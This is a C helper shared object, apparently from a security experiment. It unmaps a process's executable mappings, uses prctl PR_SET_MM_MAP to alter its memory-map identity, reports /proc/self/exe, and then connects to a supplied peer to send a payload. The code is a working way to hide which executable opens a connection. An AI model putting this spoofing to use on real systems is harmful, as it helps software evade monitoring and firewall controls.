/* Helper shared object for the userns PR_SET_MM_MAP experiment.
 * Runs from a separately mapped shared object after the main executable's
 * file mappings are unmapped. Reports prctl result and can connect to the
 * observation peer from the same process.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdio.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <unistd.h>

#ifndef PR_SET_MM
#define PR_SET_MM 35
#endif
#ifndef PR_SET_MM_MAP
#define PR_SET_MM_MAP 14
#endif

__attribute__((visibility("default")))
void spoof_after_unmap(int xfd, unsigned long start, unsigned long end,
                       const void *map, unsigned int map_size,
                       const void *sa, unsigned int sa_len,
                       const char *payload, unsigned int payload_len)
{
    char out[1024];
    char exe[512];
    int n;
    ssize_t r;

    (void)xfd;
    if (end > start)
        (void)munmap((void *)start, end - start);

    errno = 0;
    long rc = syscall(SYS_prctl, PR_SET_MM, PR_SET_MM_MAP, map,
                      (unsigned long)map_size, 0UL);
    int e = errno;
    r = readlink("/proc/self/exe", exe, sizeof(exe) - 1);
    if (r > 0)
        exe[r] = '\0';
    else
        snprintf(exe, sizeof(exe), "unavailable");
    n = snprintf(out, sizeof(out),
                 "AFTER_UNMAP prctl_rc=%ld errno=%d exe=%s\n", rc, e, exe);
    if (n > 0)
        (void)write(1, out, (size_t)n);

    if (sa && sa_len > 0) {
        int fd = socket(AF_INET, SOCK_STREAM, 0);
        if (fd >= 0) {
            int c = connect(fd, (const struct sockaddr *)sa, (socklen_t)sa_len);
            int ce = errno;
            if (c == 0) {
                if (payload && payload_len)
                    (void)write(fd, payload, payload_len);
                char ack[128];
                (void)read(fd, ack, sizeof(ack));
                n = snprintf(out, sizeof(out),
                             "SPOOF_CONNECT_DONE case=spoof_userns_unmap pid=%ld exe=%s\n",
                             (long)getpid(), exe);
                if (n > 0)
                    (void)write(1, out, (size_t)n);
            } else {
                n = snprintf(out, sizeof(out),
                             "SPOOF_CONNECT_FAIL case=spoof_userns_unmap errno=%d\n",
                             ce);
                if (n > 0)
                    (void)write(1, out, (size_t)n);
            }
            close(fd);
        }
    }
    _exit(0);
}
